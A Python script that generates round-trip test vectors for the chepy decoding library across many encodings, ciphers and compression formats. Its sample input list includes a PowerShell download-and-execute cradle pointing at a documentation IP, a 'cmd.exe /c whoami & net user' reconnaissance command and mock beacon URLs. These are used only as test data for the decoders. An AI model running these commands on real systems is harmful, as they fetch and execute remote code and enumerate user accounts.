"""Differential reference vectors: chepy 7.6.0's encoder makes the input, chepy's decoder the expected output.

Run with chepy 7.6.0 installed (a scratch venv): python gen_differential.py out.jsonl. gzip inputs carry a
timestamp and to_letter_number_code picks numbers at random, so those rows differ between runs; the decoded
outputs do not.
"""

import base64
import json
import random
import sys

from chepy import Chepy

rng = random.Random(20261205)
TEXT = [
    "http://203.0.113.9/beacon",
    "https://cdn.example.org/a/b.ps1?x=1",
    "198.51.100.23",
    "evil.example.com",
    "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/p')",
    "cmd.exe /c whoami & net user",
    "d41d8cd98f00b204e9800998ecf8427e",  # pragma: allowlist secret
    "Hello, World! 123",
    "a",
    "The quick brown fox jumps over the lazy dog",
]
WORDS = ["hello world", "attack at dawn", "beacon", "secret message here", "abc", "thequickbrownfox"]


def rbytes():
    return bytes(rng.randrange(256) for _ in range(rng.randrange(1, 48)))


def enc(v):
    if isinstance(v, bytearray):
        return {"ba": base64.b64encode(bytes(v)).decode()}
    if isinstance(v, bytes):
        return {"b": base64.b64encode(v).decode()}
    if isinstance(v, str):
        return {"s": v}
    if isinstance(v, bool) or v is None or isinstance(v, (int, float)):
        return {"v": v}
    if isinstance(v, (list, tuple)):
        return {"l": [enc(x) for x in v]}
    if isinstance(v, dict):
        return {"d": [[enc(k), enc(x)] for k, x in v.items()]}
    return {"r": repr(v)[:200]}


out = open(sys.argv[1], "w")


def case(dec, encoded, args=(), kwargs=None):
    kwargs = kwargs or {}
    row = {"op": dec, "args": enc(list(args)), "kwargs": enc(kwargs), "in": enc(encoded), "source": "differential"}
    try:
        c = Chepy(encoded)
        getattr(c, dec)(*args, **kwargs)
        row["out"] = enc(c.state)
    except Exception as e:
        row["error"] = type(e).__name__
    out.write(json.dumps(row) + "\n")


def roundtrip(dec, encode, samples, eargs=(), ekw=None, dargs=(), dkw=None):
    for s in samples:
        try:
            c = Chepy(s)
            getattr(c, encode)(*eargs, **(ekw or {}))
            encoded = c.state
        except Exception:
            continue
        case(dec, encoded, dargs, dkw)


def B():
    return [rbytes() for _ in range(6)]


for name in (
    "base58",
    "base85",
    "base16",
    "base32",
    "base92",
    "base45",
    "base91",
    "base64",
    "hex",
    "hexdump",
    "url_encoding",
    "charcode",
    "decimal",
    "binary",
    "octal",
    "html_entity",
    "base36",
    "base65536",
    "base62",
    "utf21",
    "uuencode",
    "quoted_printable",
    "messagepack",
    "zeckendorf",
    "twin_hex",
    "fullwidth",
    "italics",
    "upside_down",
    "punycode",
    "rison",
):
    roundtrip(
        f"from_{name}",
        f"to_{name}",
        TEXT
        + (
            B()
            if name
            in (
                "base58",
                "base85",
                "base16",
                "base32",
                "base64",
                "hex",
                "base45",
                "base91",
                "base92",
                "uuencode",
                "quoted_printable",
                "zeckendorf",
            )
            else []
        ),
    )
roundtrip("from_base64", "to_base64", TEXT, ekw={"alphabet": "url_safe"}, dkw={"alphabet": "url_safe"})
roundtrip("from_charcode", "to_charcode", TEXT, ekw={"base": 10}, dkw={"base": 10})
for name in ("braille", "nato", "wingdings", "bacon", "morse_code", "letter_number_code"):
    roundtrip(f"from_{name}", f"to_{name}", WORDS + [w.upper() for w in WORDS])
for name in ("cetacean", "railfence"):
    roundtrip(f"{name}_decode", f"{name}_encode", WORDS + TEXT)
for key in ("KEY", "lemon"):
    roundtrip("vigenere_decode", "vigenere_encode", WORDS + [w.upper() for w in WORDS], eargs=(key,), dargs=(key,))
    roundtrip("bifid_decode", "bifid_encode", WORDS, ekw={"key": key}, dkw={"key": key})
for a, b in ((5, 8), (7, 3)):
    roundtrip("affine_decode", "affine_encode", WORDS, ekw={"a": a, "b": b}, dkw={"a": a, "b": b})
for k in (2, 3, 5):
    roundtrip("railfence_decode", "railfence_encode", WORDS + TEXT, ekw={"key": k}, dkw={"key": k})
for op in ("rot_13", "rot_47", "rot_8000", "reverse"):
    roundtrip(op, op, TEXT + WORDS)
for s in TEXT + WORDS:
    case("rot_47_bruteforce", s)
for key in ("41", "secret", "ff"):
    for s in TEXT:
        c = Chepy(s)
        c.xor(key=key, key_type="hex" if len(key) == 2 else "utf8")
        x = c.state
        case("xor", x, kwargs={"key": key, "key_type": "hex" if len(key) == 2 else "utf8"})
        case("xor_bruteforce", x, kwargs={"length": 1})
for comp, dec in (
    ("gzip_compress", "gzip_decompress"),
    ("bzip_compress", "bzip_decompress"),
    ("zlib_compress", "zlib_decompress"),
    ("lzma_compress", "lzma_decompress"),
):
    roundtrip(dec, comp, TEXT + B())
roundtrip("unescape_string", "escape_string", TEXT + ["a\\nb\\tc", "\\x41\\u0042"])
for s in TEXT + WORDS:
    case("decode_bytes", s.encode())
    case("from_bytes", s.encode())
    case("decode_bruteforce", s.encode("utf-16-le"))
for r in (16, 36):
    roundtrip("from_base", "to_base", ["12345", "999999999"], eargs=(r,), dargs=(r,))
for s in TEXT[:4]:
    c = Chepy(s)
    c.zip_compress("payload.txt")
    z = c.state
    case("unzip_one", z, args=("payload.txt",))
    case("unzip_all", z)
out.close()
